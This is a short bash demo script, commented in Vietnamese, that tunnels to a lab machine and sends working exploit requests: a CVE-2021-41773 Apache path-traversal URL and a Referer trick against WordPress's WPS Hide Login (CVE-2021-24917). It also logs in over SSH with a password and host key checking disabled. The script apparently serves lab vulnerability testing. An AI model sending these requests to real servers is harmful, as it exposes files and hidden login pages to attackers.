#!/usr/bin/env bash
# demo.sh — live demo truy cập web lab qua URL ingress (chạy trên WSL/workspace).
# Usage: bash demo.sh [41773|24917|all]
set -u

resolve_flag() { echo "--resolve $1:18080:127.0.0.1"; }
say()  { printf '\n== %s ==\n' "$*"; }

# 1. Đảm bảo tunnel sống
if ! ss -tln 2>/dev/null | grep -q ':18080\b'; then
  echo "== Mở tunnel == (đặt ARMU_LABTEST_PASS để tự chạy, hoặc tự gõ lệnh dưới rồi chạy lại)"
  if [ -n "${ARMU_LABTEST_PASS:-}" ]; then
    sshpass -p "$ARMU_LABTEST_PASS" ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null \
      -o ExitOnForwardFailure=yes -N -f -L 18080:127.0.0.1:80 labtest@192.168.153.141 && echo "tunnel opened"
  else
    echo "  sshpass -p '<pass>' ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null \\"
    echo "    -o ExitOnForwardFailure=yes -N -f -L 18080:127.0.0.1:80 labtest@192.168.153.141"
    exit 2
  fi
  sleep 1
fi
ss -tln 2>/dev/null | grep -q ':18080\b' || { echo "TUNNEL STILL DOWN"; exit 1; }
say "Tunnel OK (127.0.0.1:18080)"

WHAT="${1:-all}"

if [ "$WHAT" = "all" ] || [ "$WHAT" = "41773" ]; then
  say "Demo A — CVE-2021-41773 (Apache path traversal) — 3 ca"
  for h in case-5tm.lab.test case-83w.lab.test case-76a.lab.test; do
    echo "--- $h:18080 ---"
    echo -n "  Server : "; curl -sS -m 8 -o /dev/null -D - $(resolve_flag "$h") "http://$h:18080/" 2>/dev/null | grep -i '^server' | tr -d '\r'
    echo -n "  marker : "; curl -sS -m 8 --path-as-is $(resolve_flag "$h") "http://$h:18080/cgi-bin/.%2e/lab-marker.txt" 2>/dev/null | head -1
  done
fi

if [ "$WHAT" = "all" ] || [ "$WHAT" = "24917" ]; then
  say "Demo B — CVE-2021-24917 (WPS Hide Login) — 2 ca"
  for h in case-s7h.lab.test case-scm.lab.test; do
    echo "--- $h:18080 ---"
    echo -n "  readme Stable tag: "; curl -sS -m 8 $(resolve_flag "$h") "http://$h:18080/wp-content/plugins/wps-hide-login/readme.txt" 2>/dev/null | grep -m1 'Stable tag'
    echo -n "  disclosure Location: "; curl -sS -m 8 -o /dev/null -D - -H "Referer: http://$h:18080/x" $(resolve_flag "$h") "http://$h:18080/wp-admin/options.php" 2>/dev/null | grep -i '^location' | head -1 | tr -d '\r'
  done
fi
